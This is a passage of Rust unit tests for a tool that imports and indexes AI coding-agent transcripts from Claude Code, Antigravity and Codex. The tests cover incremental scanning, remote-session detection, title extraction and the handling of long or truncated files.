        let root = tmp_dir("incremental");
        let proj = root.join("-w-app");
        std::fs::create_dir_all(&proj).unwrap();
        let a = proj.join("aaaaaaaa-0000-4000-8000-000000000001.jsonl");
        let b = proj.join("bbbbbbbb-0000-4000-8000-000000000002.jsonl");
        let empty = proj.join("cccccccc-0000-4000-8000-000000000003.jsonl");
        std::fs::write(&a, claude_line("u1", "first") + "not json\n").unwrap();
        std::fs::write(&b, claude_line("u2", "other")).unwrap();
        std::fs::write(&empty, "{\"type\":\"summary\"}\n").unwrap();
        for (file, at) in [(&a, 3_000), (&b, 2_000), (&empty, 1_000)] {
            set_mtime(file, at);
        }
        let known = KnownTranscripts::default();
        let scan = || scan_folder(&root, ExternalAgentSource::ClaudeCode, &known);

        let (first, report) = scan();
        assert!(first.iter().all(|f| f.is_read));
        assert_eq!((report.scanned_files, report.bad_lines), (3, 1));
        assert_eq!(report.unreadable_or_empty_files, 1);

        // Same size and time, other text: only someone who opens the file could notice.
        std::fs::write(&b, claude_line("u2", "OTHER")).unwrap();
        set_mtime(&b, 2_000);
        let (second, again) = scan();
        assert_eq!(
            again, report,
            "an unchanged folder reports the same numbers"
        );
        assert!(second.iter().all(|f| !f.is_read && f.turns.is_empty()));
        assert_eq!(known.reads(), 3);
        for (old, new) in first.iter().zip(&second) {
            assert_eq!(old.external_session_id, new.external_session_id);
            assert_eq!((&old.title, &old.folder), (&new.title, &new.folder));
        }

        append(&a, &claude_line("u3", "second"));
        std::fs::create_dir_all(b.with_extension("").join("subagents")).unwrap();
        let (third, _) = scan();
        assert!(third[0].is_read);
        assert_eq!(third[0].turns.len(), 2);
        assert!(!third[1].is_read, "b did not change");
        std::fs::write(b.with_extension("").join("subagents/agent-1.jsonl"), "{}\n").unwrap();
        let (fourth, _) = scan();
        assert!(!fourth[0].is_read);
        assert_eq!(fourth[1].subagent_count, 1, "a new sub-agent counts too");
        // The scan a person points at a folder always reads.
        let (plain, _) = scan_external_transcript_directory_with_report(
            &root,
            ExternalAgentSource::ClaudeCode,
            9,
        );
        assert!(plain.iter().all(|s| !s.turns.is_empty()));
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_claude_session_is_remote_by_its_own_note() {
        let root = tmp_dir("remote");
        let session = |n: u8, notes: &[(&str, Value)]| {
            let id = format!("aaaaaaaa-0000-4000-8000-00000000000{n}");
            let mut text = claude_line("u1", "first");
            for (of, bridge) in notes {
                let of = of.replace("own", &id);
                let note = serde_json::json!({"type": "bridge-session", "sessionId": of,
                    "bridgeSessionId": bridge, "lastSequenceNum": 1});
                text += &format!("{note}\n{}", claude_line("u2", "more"));
            }
            let path = root.join(format!("{id}.jsonl"));
            std::fs::write(&path, text).unwrap();
            set_mtime(&path, 1_000 - u64::from(n));
            path
        };
        let set = Value::from("cse_secret");
        // Ended later: it was remote once.
        let remote = session(1, &[("own", set.clone()), ("own", "".into())]);
        // A copy holds the notes of the original.
        session(2, &[("another", set.clone()), ("another", "".into())]);
        session(3, &[("own", "".into())]);
        session(4, &[("own", Value::Null), ("own", 7.into())]);
        let grows = session(5, &[]);
        let known = KnownTranscripts::default();
        let scan = || scan_folder(&root, ExternalAgentSource::ClaudeCode, &known).0;
        let marks = |found: &[Listed]| found.iter().map(|f| f.remote).collect::<Vec<_>>();
        let first = scan();
        assert_eq!(marks(&first), [true, false, false, false, false]);
        assert!(!serde_json::to_string(&*first[0]).unwrap().contains("cse_"));
        let second = scan();
        assert!(second.iter().all(|f| !f.is_read));
        assert_eq!(marks(&second), marks(&first), "known without reading again");

        append(
            &grows,
            "{\"type\":\"bridge-session\",\"bridgeSessionId\":\"cse_x\"}\n",
        );
        set_mtime(&grows, 995);
        assert!(!scan()[4].remote, "nobody knows whose note this is");
        let uploaded = std::fs::read_to_string(&remote).unwrap();
        let name = remote.file_name().unwrap().to_str().unwrap();
        let uploaded = parse_raw_transcript_payload(name, &uploaded, None, None).unwrap();
        assert!(uploaded.remote);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_claude_session_keeps_all_its_remote_names() {
        let root = tmp_dir("remote-ids");
        let id = "aaaaaaaa-0000-4000-8000-000000000001";
        let note = |of: &str, bridge: &str| {
            let note = serde_json::json!({"type": "bridge-session", "sessionId": of,
                "bridgeSessionId": bridge});
            format!("{note}\n")
        };
        let path = root.join(format!("{id}.jsonl"));
        let text = [
            claude_line("u1", "first"),
            note(id, "cse_01Ab"),
            note("another", "cse_09Zz"),
            note(id, ""),
            note(id, "session_02Cd"),
            note(id, "cse_01Ab"),
            note(id, "not a name"),
        ];
        std::fs::write(&path, text.concat()).unwrap();
        let known = KnownTranscripts::default();
        let scan = || {
            let (mut found, _) = scan_folder(&root, ExternalAgentSource::ClaudeCode, &known);
            found.remove(0)
        };
        assert_eq!(scan().remote_ids, ["01Ab", "02Cd"]);
        let again = scan();
        assert!(!again.is_read);
        assert_eq!(again.remote_ids, ["01Ab", "02Cd"]);
        let _ = std::fs::remove_dir_all(&root);
    }

    /// A step as Antigravity writes it.
    fn step(n: u64, source: &str, kind: &str, more: Value) -> String {
        let mut row = serde_json::json!({"step_index": n, "source": source, "type": kind,
            "status": "DONE", "created_at": format!("2026-12-08T10:30:{n:02}Z")});
        let more = more.as_object().unwrap().clone();
        row.as_object_mut().unwrap().extend(more);
        format!("{row}\n")
    }

    fn asks(n: u64, content: &str) -> String {
        let content = format!(
            "{content}\n<ADDITIONAL_METADATA>\nThe current local time is: now.\n</ADDITIONAL_METADATA>"
        );
        step(
            n,
            "USER_EXPLICIT",
            "USER_INPUT",
            serde_json::json!({"content": content}),
        )
    }

    /// What the model does: an answer (may be empty), and the tools it calls with a path.
    fn plans(n: u64, answer: &str, tools: &[(&str, &str)]) -> String {
        let tools: Vec<Value> = tools
            .iter()
            .map(|(name, path)| {
                serde_json::json!({"name": name, "args": {"Path": Value::from(*path).to_string()}})
            })
            .collect();
        let mut more = serde_json::json!({"model": "gemini-x", "thinking": "hidden thought"});
        if !answer.is_empty() {
            more["content"] = answer.into();
        }
        if !tools.is_empty() {
            more["tool_calls"] = tools.into();
        }
        step(n, "MODEL", "PLANNER_RESPONSE", more)
    }

    fn write_antigravity_chat(brain: &Path, id: &str, rows: &[String]) -> PathBuf {
        let logs = brain.join(id).join(".system_generated/logs");
        std::fs::create_dir_all(&logs).unwrap();
        let path = logs.join("transcript.jsonl");
        std::fs::write(&path, rows.concat()).unwrap();
        path
    }

    #[test]
    fn an_antigravity_transcript_becomes_a_chat() {
        let root = tmp_dir("antigravity-steps");
        let hidden = |n, kind: &str| {
            step(
                n,
                "SYSTEM",
                kind,
                serde_json::json!({"content": "hidden note", "error": "hidden"}),
            )
        };
        let rows = [
            asks(
                0,
                "<USER_REQUEST>\nFix the <b>login</b> page\nplease\n</USER_REQUEST>",
            ),
            plans(
                1,
                "",
                &[
                    ("read_file", "C:\\a\\one.rs"),
                    ("read_file", "C:\\a\\two.rs"),
                ],
            ),
            step(
                2,
                "MODEL",
                "GENERIC",
                serde_json::json!({"content": "hidden output"}),
            ),
            hidden(3, "ERROR_MESSAGE"),
            plans(
                4,
                "",
                &[("edit_file", "C:\\a\\one.rs"), ("invoke_subagent", "")],
            ),
            hidden(5, "SYSTEM_MESSAGE"),
            plans(6, "Done.", &[]),
            hidden(7, "CHECKPOINT"),
            asks(
                8,
                "Comments on artifact URI: x\n\nToo long.\n\n<USER_REQUEST>\n\n</USER_REQUEST>",
            ),
            plans(9, "", &[("run_command", "")]),
        ];
        let path = write_antigravity_chat(&root, "chat-1", &rows);
        let source = ExternalAgentSource::Antigravity;
        let read = || {
            parse_generic_agent_jsonl_file(&path, source, "w")
                .unwrap()
                .unwrap()
        };
        let chat = read();
        assert_eq!(chat.title, "Fix the <b>login</b> page");
        assert_eq!(chat.external_session_id, "chat-1");
        assert_eq!(
            (chat.folder.as_str(), chat.working_dir.as_deref()),
            ("w", None)
        );
        assert_eq!((chat.subagent_count, chat.bad_lines), (1, 0));
        assert_eq!(chat.touched_files, ["C:\\a\\one.rs", "C:\\a\\two.rs"]);
        let turns: Vec<_> = chat
            .turns
            .iter()
            .map(|t| {
                (
                    t.role.as_str(),
                    t.content.as_str(),
                    t.key.as_deref().unwrap(),
                )
            })
            .collect();
        assert_eq!(
            turns,
            [
                (
                    "user",
                    "Fix the <b>login</b> page\nplease",
                    "antigravity:chat-1:0"
                ),
                ("assistant", "Done.", "antigravity:chat-1:6"),
                (
                    "user",
                    "Comments on artifact URI: x\n\nToo long.",
                    "antigravity:chat-1:8"
                ),
                (
                    "assistant",
                    "Tools run: run_command",
                    "antigravity:chat-1:9:tools"
                ),
            ]
        );
        let answer = &chat.turns[1];
        assert_eq!(
            answer.tool_actions,
            ["read_file", "edit_file", "invoke_subagent"]
        );
        assert_eq!(answer.model_hint.as_deref(), Some("gemini-x"));
        assert_eq!(answer.timestamp.as_deref(), Some("2026-12-08T10:30:06Z"));
        assert!(!serde_json::to_string(&chat).unwrap().contains("hidden"));

        // The answer comes: the keys of what was there stay, and the tools move into it.
        append(&path, &plans(10, "Shorter now.", &[]));
        let later = read();
        assert_eq!(later.turns.len(), 4);
        assert_eq!(later.turns[2].key, chat.turns[2].key);
        assert_eq!(later.turns[3].tool_actions, ["run_command"]);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn cut_antigravity_texts_are_taken_from_the_full_transcript() {
        let root = tmp_dir("antigravity-cut");
        let cut = |n, source: &str, kind: &str, content: &str| {
            let more = serde_json::json!({"content": content, "truncated_fields": ["content"]});
            step(n, source, kind, more)
        };
        let answer = "the beginning\n<truncated 9 bytes>\nthe end";
        let rows = [
            asks(0, "<USER_REQUEST>\nExplain\n</USER_REQUEST>"),
            cut(1, "MODEL", "PLANNER_RESPONSE", answer),
        ];
        let path = write_antigravity_chat(&root, "chat", &rows);
        let source = ExternalAgentSource::Antigravity;
        let read = || {
            let chat = parse_generic_agent_jsonl_file(&path, source, "w").unwrap();
            chat.unwrap().turns.remove(1).content
        };
        assert_eq!(read(), answer, "better than nothing");
        let full = plans(1, "the beginning, the middle, the end", &[]);
        std::fs::write(path.with_file_name("transcript_full.jsonl"), full).unwrap();
        assert_eq!(read(), "the beginning, the middle, the end");
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn antigravity_subagents_are_not_unreadable_chats() {
        let root = tmp_dir("antigravity-subagents");
        let request = |text: &str| asks(0, &format!("<USER_REQUEST>\n{text}\n</USER_REQUEST>"));
        let brain = root.join("brain");
        write_antigravity_chat(&brain, "chat", &[request("Hello"), plans(1, "Hi", &[])]);
        let order = step(
            0,
            "SYSTEM",
            "SYSTEM_MESSAGE",
            serde_json::json!({"content": "Do it"}),
        );
        write_antigravity_chat(&brain, "helper", &[order, plans(1, "Did it", &[])]);
        write_antigravity_chat(&brain, "broken", &["{}\n".to_string()]);
        // Its question is damaged. That does not make it a helper of an agent.
        let half = "{\"step_index\":0,\"type\":\"USER_INPUT\",\"cont\n".to_string();
        write_antigravity_chat(&brain, "cut", &[half, plans(1, "Fine", &[])]);
        // The older form, and one of Mirk's own runs.
        let old = "{\"role\":\"user\",\"content\":\"old\"}\n".to_string();
        write_antigravity_chat(&brain, "old", &[old]);
        let ours = request(&format!("{MIRK_PROMPT_TAG}\nReview this"));
        write_antigravity_chat(&brain, "ours", &[ours, plans(1, "Fine", &[])]);
        let db = root.join("conversations");
        std::fs::create_dir_all(&db).unwrap();
        let known = KnownTranscripts::default();
        let scan = || {
            let (found, report) = scan_folder(&brain, ExternalAgentSource::Antigravity, &known);
            let mut ids: Vec<_> = found
                .iter()
                .map(|f| (f.external_session_id.clone(), f.working_dir.clone()))
                .collect();
            ids.sort();
            let counts = (
                report.scanned_files,
                report.skipped_subagent_files,
                report.unreadable_or_empty_files,
            );
            (ids, counts)
        };
        let chats = |folder: Option<&str>| {
            vec![
                ("chat".to_string(), folder.map(ToString::to_string)),
                ("old".to_string(), None),
            ]
        };
        assert_eq!(scan(), (chats(None), (5, 1, 3)));
        assert_eq!(scan(), (chats(None), (5, 1, 3)), "from memory");

        // The folder stands in the database, which may come later than the transcript.
        let db = rusqlite::Connection::open(db.join("chat.db")).unwrap();
        let uri = b"file:///srv/app";
        let mut about = vec![0x0a, 17, 0x0a, 15];
        about.extend(uri);
        about.extend([0x3a, 15]);
        about.extend(uri);
        db.execute_batch(
            "CREATE TABLE trajectory_metadata_blob (data BLOB); CREATE TABLE steps (metadata BLOB);",
        )
        .unwrap();
        db.execute("INSERT INTO trajectory_metadata_blob VALUES (?1)", [about])
            .unwrap();
        drop(db);
        assert_eq!(scan().0, chats(Some("/srv/app")));
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn an_uploaded_antigravity_transcript_is_a_chat_of_its_own() {
        let upload = |rows: &[String]| {
            let name = "transcript.jsonl";
            parse_raw_transcript_payload_all(name, &rows.concat(), None, None)
        };
        let first = asks(0, "<USER_REQUEST>\nOne\n</USER_REQUEST>");
        let one = upload(std::slice::from_ref(&first)).remove(0);
        let more = upload(&[first.clone(), plans(1, "Yes", &[])]).remove(0);
        let two = upload(&[asks(0, "<USER_REQUEST>\nTwo\n</USER_REQUEST>")]).remove(0);
        assert_eq!(one.external_session_id, more.external_session_id);
        assert_ne!(one.external_session_id, two.external_session_id);
        assert!(upload(&[plans(1, "Yes", &[])]).is_empty(), "a subagent");

        // How Mirk reads a session it began itself: behind a line of its own.
        let ours = asks(
            0,
            &format!("<USER_REQUEST>\n{MIRK_PROMPT_TAG}\nHi\n</USER_REQUEST>"),
        );
        assert!(upload(std::slice::from_ref(&ours)).is_empty());
        let line = "{\"id\":\"mark\",\"role\":\"user\",\"content\":\"-\"}\n".to_string();
        let ours = upload(&[line, ours, plans(1, "Hello", &[])]).remove(0);
        let keys: Vec<_> = ours.turns.iter().map(|t| t.key.clone().unwrap()).collect();
        assert_eq!(keys.len(), 3);
        assert!(keys[0].ends_with(":mark"));
    }

    #[test]
    fn the_words_of_an_antigravity_request() {
        let request = antigravity_request;
        assert_eq!(request("  no tags "), "no tags");
        assert_eq!(
            request("<USER_REQUEST>\nWhat does </USER_REQUEST> mean?\n</USER_REQUEST>\n<X>y</X>"),
            "What does </USER_REQUEST> mean?"
        );
        assert_eq!(
            request("<X>\ny\n</X>\n<USER_REQUEST>\nHi\n<ADDITIONAL_METADATA>z"),
            "Hi"
        );
        let picture = |kind: &str| {
            let empty = asks(0, "<USER_REQUEST>\n\n</USER_REQUEST>");
            let mut row: Value = serde_json::from_str(&empty).unwrap();
            row["media"] = serde_json::json!([{"mime_type": kind, "uri": "file:///x"}]);
            let rows = format!(
                "{row}\n{}",
                asks(1, "<USER_REQUEST>\nSee it?\n</USER_REQUEST>")
            );
            let hint = Path::new("transcript.jsonl");
            let chat =
                parse_generic_agent_jsonl_str(hint, &rows, ExternalAgentSource::Antigravity, "w");
            let chat = chat.unwrap().unwrap();
            (chat.turns[0].content.clone(), chat.title)
        };
        let seen = |line: &str| (line.to_string(), "See it?".to_string());
        assert_eq!(picture("image/png"), seen("[Image]"));
        assert_eq!(picture("audio/mpeg"), seen("[Audio]"));
        assert_eq!(picture("application/pdf"), seen("[File]"));
    }

    #[test]
    fn a_codex_session_is_remote_when_a_phone_began_it() {
        let parse = |originators: &[&str], source| {
            let metas = originators.iter().zip(["a", "b"]).map(|(originator, id)| {
                serde_json::json!({"type": "session_meta",
                    "payload": {"id": id, "originator": originator, "cwd": format!("/w/{id}")}})
            });
            let mut lines: Vec<String> = metas.map(|meta| meta.to_string()).collect();
            lines.push(r#"{"role":"user","content":"one"}"#.into());
            let path = Path::new("rollout-1-a.jsonl");
            let session = parse_generic_agent_jsonl_str(path, &lines.join("\n"), source, "w");
            let session = session.unwrap().unwrap();
            if !originators.is_empty() {
                assert_eq!(session.external_session_id, "a");
                assert_eq!(session.working_dir.as_deref(), Some("/w/a"));
            }
            session.remote
        };
        let codex = ExternalAgentSource::CodexCli;
        assert!(parse(&["codex_work_mobile"], codex));
        assert!(parse(&["codex_chatgpt_ios_remote"], codex));
        assert!(parse(&["codex_chatgpt_android_remote"], codex));
        assert!(!parse(&["codex_work_desktop"], codex));
        assert!(!parse(&["codex_work_mobile_2"], codex));
        assert!(!parse(&[], codex));
        // The second entry is that of the session it was copied from.
        assert!(!parse(&["codex-tui", "codex_work_mobile"], codex));
        assert!(!parse(
            &["codex_work_mobile"],
            ExternalAgentSource::GeminiCli
        ));
    }

    #[test]
    fn a_huge_claude_session_is_read_without_what_tools_printed() {
        let root = tmp_dir("huge");
        let id = "aaaaaaaa-0000-4000-8000-000000000001";
        let path = root.join(format!("{id}.jsonl"));
        {
            use std::io::Write;
            let mut file = std::io::BufWriter::new(std::fs::File::create(&path).unwrap());
            file.write_all(claude_line("u1", "first").as_bytes())
                .unwrap();
            let printed = "x".repeat(4 << 20);
            for _ in 0..=MAX_TRANSCRIPT_BYTES / printed.len() {
                write!(
                    file,
                    r#"{{"type":"user","message":{{"content":[{{"type":"tool_result","content":"{printed}"}}]}}}}"#
                )
                .unwrap();
                file.write_all(b"\n").unwrap();
            }
            write!(
                file,
                r#"{{"type":"bridge-session","sessionId":"{id}","bridgeSessionId":"cse_x"}}"#
            )
            .unwrap();
            file.write_all(b"\n").unwrap();
            file.write_all(claude_line("u2", "last").as_bytes())
                .unwrap();
        }
        assert!(std::fs::metadata(&path).unwrap().len() > MAX_TRANSCRIPT_BYTES as u64);
        let session = parse_claude_code_jsonl_file(&path).unwrap().unwrap();
        let texts: Vec<_> = session.turns.iter().map(|t| t.content.as_str()).collect();
        assert_eq!(texts, ["first", "last"]);
        assert!(session.remote);

        // What is too large even so is read once, not by every scan.
        std::fs::File::create(&path)
            .unwrap()
            .set_len(MAX_TRANSCRIPT_BYTES as u64 + 1)
            .unwrap();
        let known = KnownTranscripts::default();
        for _ in 0..2 {
            let (found, report) = scan_folder(&root, ExternalAgentSource::ClaudeCode, &known);
            assert_eq!((found.len(), report.unreadable_or_empty_files), (0, 1));
        }
        assert_eq!(known.reads(), 1);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_session_is_skipped_only_after_that_version_was_stored() {
        /// Another program writes while the session is stored.
        struct Busy(PathBuf);
        impl SessionSink for Busy {
            fn needs(&mut self, found: &FoundSession) -> bool {
                found.stored_mark().is_none()
            }
            fn store(&mut self, session: ImportedAgentSession) -> Option<Option<u64>> {
                assert_eq!(session.turns.len(), 2);
                append(&self.0, "{\"role\":\"user\",\"content\":\"three\"}\n");
                Some(Some(8))
            }
        }

        let root = tmp_dir("receipt");
        let file = root.join("rollout-1.jsonl");
        std::fs::write(&file, "{\"role\":\"user\",\"content\":\"one\"}\n").unwrap();
        let known = KnownTranscripts::default();
        let codex = ExternalAgentSource::CodexCli;
        let scan = |sink: &mut dyn SessionSink, shape: &Shape| {
            let mut scan = Scan::new(Some(&known), sink);
            scan_transcript_directory(&root, codex, 9, shape, &mut scan);
        };
        // Read before, but never stored: the messages can still be had.
        for _ in 0..2 {
            let mut full = Store {
                refuses: true,
                ..Store::default()
            };
            scan(&mut full, &unshaped());
            assert_eq!(full.listed[0].turns[0].content, "one");
            assert!(full.listed[0].turns[0].timestamp.is_some());
        }
        let is_read = |shape: &Shape| {
            let mut store = Store::default();
            scan(&mut store, shape);
            store.listed[0].is_read
        };
        assert!(is_read(&unshaped()));
        assert!(!is_read(&unshaped()));
        // A new title or directory from the Codex database has to be stored as well.
        let titled: Shape = Arc::new(|session| session.title = "From the database".into());
        assert!(is_read(&titled));
        assert!(!is_read(&titled));

        // The file grew after it was read: storing the old version must not hide the new line.
        append(&file, "{\"role\":\"assistant\",\"content\":\"two\"}\n");
        scan(&mut Busy(file.clone()), &titled);
        let mut store = Store::default();
        scan(&mut store, &titled);
        assert_eq!(store.listed[0].turns.len(), 3);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn forgetting_transcripts_is_limited_to_the_given_agents() {
        let root = tmp_dir("forget");
        std::fs::write(
            root.join("a.jsonl"),
            "{\"role\":\"user\",\"content\":\"hi\"}\n",
        )
        .unwrap();
        let known = KnownTranscripts::default();
        let is_read = || scan_folder(&root, ExternalAgentSource::Antigravity, &known).0[0].is_read;
        assert!(is_read());
        known.forget(Some(&["ollama_app"]));
        assert!(!is_read());
        known.forget(Some(&["antigravity"]));
        assert!(is_read());
        known.forget(None);
        assert!(is_read());
        let _ = std::fs::remove_dir_all(&root);
    }

    const LONG: usize = LONG_TRANSCRIPT as usize;

    /// A row of so many bytes, as tools print them. It is no part of the conversation.
    fn printed(bytes: usize) -> String {
        format!(
            "{{\"type\":\"user\",\"toolUseResult\":\"{}\"}}\n",
            "x".repeat(bytes)
        )
    }

    fn claude_file(root: &Path, n: u8) -> PathBuf {
        root.join(format!("aaaaaaaa-0000-4000-8000-00000000000{n}.jsonl"))
    }

    #[test]
    fn long_transcripts_are_left_for_later() {
        let root = tmp_dir("long");
        let long = claude_file(&root, 1);
        std::fs::write(&long, claude_line("u1", "long") + &printed(LONG)).unwrap();
        std::fs::write(claude_file(&root, 2), claude_line("u2", "small")).unwrap();
        set_mtime(&claude_file(&root, 2), 1_000);
        let known = KnownTranscripts::default();
        let scan = |store: &mut Store| {
            let mut scan = Scan::new(Some(&known), store);
            scan.later = Some(Vec::new());
            let claude = ExternalAgentSource::ClaudeCode;
            let (sessions, _) = scan_transcript_directory(&root, claude, 9, &unshaped(), &mut scan);
            assert_eq!(sessions, 2);
            assert!(scan.has(claude, "aaaaaaaa-0000-4000-8000-000000000001"));
            scan.later.unwrap()
        };
        let mut store = Store::default();
        let mut later = scan(&mut store);
        assert_eq!(store.listed.len(), 1);
        assert_eq!(store.listed[0].title, "small");
        assert_eq!(later.len(), 1);
        assert_eq!(later[0].path(), long);

        // Broken off: nothing is stored, and nothing counts as read.
        let mut store = Store::default();
        let stop = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let asked = Arc::clone(&stop);
        let stop = move || asked.fetch_add(1, std::sync::atomic::Ordering::Relaxed) > 2;
        let transcript = later.remove(0);
        gentle_reading::run(true, Arc::new(stop), || {
            read_long_transcript(transcript.clone(), &known, &mut store);
        });
        assert_eq!((store.listed.len(), known.reads()), (0, 2));
        assert_eq!(scan(&mut store).len(), 1);

        let mut store = Store::default();
        for _ in 0..2 {
            read_long_transcript(transcript.clone(), &known, &mut store);
        }
        assert_eq!(known.reads(), 3, "the second time it is known");
        assert_eq!(store.listed[0].title, "long");
        assert!(scan(&mut store).is_empty());
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_slow_read_does_not_undo_a_newer_one() {
        let root = tmp_dir("overtaken");
        let file = claude_file(&root, 1);
        std::fs::write(&file, claude_line("u1", "old") + &printed(LONG)).unwrap();
        set_mtime(&file, 1_000);
        let known = Arc::new(KnownTranscripts::default());
        let claude = ExternalAgentSource::ClaudeCode;
        let (mut found, _) = scan_folder(&root, claude, &known);
        let session = found.remove(0).session;
        append(&file, &claude_line("u2", "more"));
        set_mtime(&file, 2_000);

        let mut store = Store::default();
        let mut scan = Scan::new(Some(&known), &mut store);
        scan.later = Some(Vec::new());
        scan_transcript_directory(&root, claude, 9, &unshaped(), &mut scan);
        let transcript = scan.later.unwrap().remove(0);
        // The person opens the chat while the file is read, and there is more in it by then. The
        // second time nothing is known of the file, as at the first start after an update.
        for is_known in [true, false] {
            if !is_known {
                known.forget(None);
            }
            let reads = known.reads();
            let (asked, opened) = (std::sync::atomic::AtomicUsize::new(0), Arc::clone(&known));
            let (path, session) = (file.clone(), session.clone());
            let stop = move || {
                if asked.fetch_add(1, std::sync::atomic::Ordering::Relaxed) == 3 {
                    let now = std::time::UNIX_EPOCH + std::time::Duration::from_secs(3_000);
                    let cost = std::time::Duration::ZERO;
                    opened.stored_elsewhere(&path, (now, 1), session.clone(), Some(7), cost);
                }
                false
            };
            gentle_reading::run(true, Arc::new(stop), || {
                read_long_transcript(transcript.clone(), &known, &mut store);
            });
            assert_eq!(known.reads(), reads + 1);
            assert!(store.listed.is_empty(), "the older text is not stored");
        }
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn only_the_end_of_a_long_transcript_is_read_for_its_last_messages() {
        let root = tmp_dir("end");
        let file = claude_file(&root, 1);
        let answer = |id: &str, text: &str| {
            let message =
                serde_json::json!({"id": id, "content": [{"type": "text", "text": text}]});
            let row = serde_json::json!({"type": "assistant", "uuid": text, "message": message});
            format!("{row}\n")
        };
        let end = |parts: &[String]| {
            std::fs::write(&file, parts.concat()).unwrap();
            let end = read_claude_code_end(&file, None).unwrap()?;
            assert_eq!(
                end.external_session_id,
                "aaaaaaaa-0000-4000-8000-000000000001"
            );
            let texts = end.turns.into_iter().map(|t| t.content);
            Some((texts.collect::<Vec<_>>().join("|"), end.title))
        };
        let long = printed(LONG);
        let is = |texts: &str, title: &str| Some((texts.to_string(), title.to_string()));
        // The first line that is read is cut off, and it is a message.
        let cut = claude_line("u0", &"x".repeat(LONG));
        let last = claude_line("u2", "last");
        assert_eq!(end(&[cut.clone(), last.clone()]), is("last", ""));
        // Another part of the first answer may be before the cut.
        let parts = [answer("m1", "one"), long.clone(), answer("m1", "two")];
        assert_eq!(end(&parts), None);
        let more = [&parts[..], &[answer("m2", "three"), last.clone()]].concat();
        assert_eq!(end(&more), is("three|last", ""));
        // A tool printed a lot after it. The second part is larger, and the whole is never read.
        let much = printed(1 << 20);
        assert_eq!(end(&[long.clone(), last.clone(), much]), is("last", ""));
        assert_eq!(end(&[last.clone(), long.clone()]), None);
        let title = "{\"type\":\"ai-title\",\"aiTitle\":\"Shop\"}\n".to_string();
        let named = |session: &str| {
            let row = serde_json::json!({"type": "custom-title", "customTitle": "Mine",
                "sessionId": format!("aaaaaaaa-0000-4000-8000-00000000000{session}")});
            format!("{row}\n")
        };
        let parts = [long.clone(), last.clone(), title];
        assert_eq!(end(&parts), is("last", "Shop"));
        // The person gave it a name long before, which counts more.
        let parts = [&[named("1")][..], &parts[..]].concat();
        assert_eq!(end(&parts), is("last", ""));
        // Without an id of its own the message could be another one with the same text.
        assert_eq!(
            end(&[cut, "{\"type\":\"user\",\"content\":\"ok\"}\n".into()]),
            None
        );
        assert_eq!(end(&[last]), is("last", ""), "a short one is read whole");
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_long_transcript_that_is_stored_to_its_end_is_not_read() {
        /// Has the chat up to this message.
        struct Filled(&'static str, usize);
        impl SessionSink for Filled {
            fn needs(&mut self, found: &FoundSession) -> bool {
                found.stored_mark().is_none()
            }
            fn store(&mut self, _: ImportedAgentSession) -> Option<Option<u64>> {
                self.1 += 1;
                Some(Some(8))
            }
            fn has_some(&mut self, found: &FoundSession) -> bool {
                found.external_session_id == "aaaaaaaa-0000-4000-8000-000000000001"
            }
            fn has_end(&mut self, end: ImportedAgentSession) -> Option<u64> {
                (end.turns.last()?.content == self.0).then_some(7)
            }
        }

        let root = tmp_dir("stored-end");
        let file = claude_file(&root, 1);
        let last = claude_line("u2", "last");
        std::fs::write(&file, claude_line("u1", "first") + &printed(LONG) + &last).unwrap();
        let scan = |known: &KnownTranscripts, store: &mut Filled, reads_all: bool| {
            let mut scan = Scan::new(Some(known), store);
            scan.later = Some(Vec::new());
            scan.reads_all = reads_all;
            let claude = ExternalAgentSource::ClaudeCode;
            scan_transcript_directory(&root, claude, 9, &unshaped(), &mut scan);
            scan.later.unwrap().len()
        };
        let known = KnownTranscripts::default();
        assert_eq!(scan(&known, &mut Filled("last", 0), true), 1);
        assert_eq!(scan(&known, &mut Filled("first", 0), false), 1);
        assert_eq!(scan(&known, &mut Filled("last", 0), false), 0);
        // From then on it is known.
        assert_eq!(scan(&known, &mut Filled("", 0), false), 0);
        assert_eq!(known.reads(), 0);
        let len = std::fs::metadata(&file).unwrap().len();
        assert_eq!(known.last_read(&file).unwrap().1, usual_cost(len));
        assert_eq!(usual_cost(64 << 20), std::time::Duration::from_secs(2));
        append(&file, &claude_line("u3", "more"));
        assert_eq!(scan(&known, &mut Filled("more", 0), false), 1);
        // An older Mirk filled the store.
        let known = KnownTranscripts::default();
        known.distrust_ends();
        assert_eq!(scan(&known, &mut Filled("more", 0), false), 1);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn the_prompt_history_waits_for_transcripts_whose_session_is_not_known() {
        let base = tmp_dir("nameless");
        let sessions = base.join("sessions");
        std::fs::create_dir_all(&sessions).unwrap();
        let id = "aaaaaaaa-0000-4000-8000-000000000001";
        let prompt = format!("{{\"session_id\":\"{id}\",\"text\":\"hello\"}}\n");
        std::fs::write(base.join("history.jsonl"), prompt).unwrap();
        let known = KnownTranscripts::default();
        let scan = |store: &mut Store| {
            let mut scan = Scan::new(Some(&known), store);
            scan.later = Some(Vec::new());
            let threads = Arc::new(HashMap::new());
            let codex = ExternalAgentSource::CodexCli;
            let (_, mut report) =
                scan_transcript_directory(&sessions, codex, 9, &unshaped(), &mut scan);
            scan_codex_leftovers(&base, &threads, &unshaped(), &mut scan, &mut report);
            scan.later.unwrap()
        };
        let meta = format!("{{\"type\":\"session_meta\",\"payload\":{{\"id\":\"{id}\"}}}}\n");
        let file = sessions.join("r1.jsonl");
        let hello = "{\"role\":\"user\",\"content\":\"hello\"}\n";
        std::fs::write(&file, meta + hello + &printed(LONG)).unwrap();
        let mut store = Store::default();
        let mut later = scan(&mut store);
        assert_eq!((later.len(), store.listed.len()), (1, 0));
        read_long_transcript(later.remove(0), &known, &mut store);
        assert!(scan(&mut store).is_empty());
        assert_eq!(store.listed[0].external_session_id, id);
        assert!(store.listed[1..].iter().all(|again| !again.is_read));

        // One that is too large tells nothing, now and later, so its prompts are all there is.
        std::fs::remove_file(&file).unwrap();
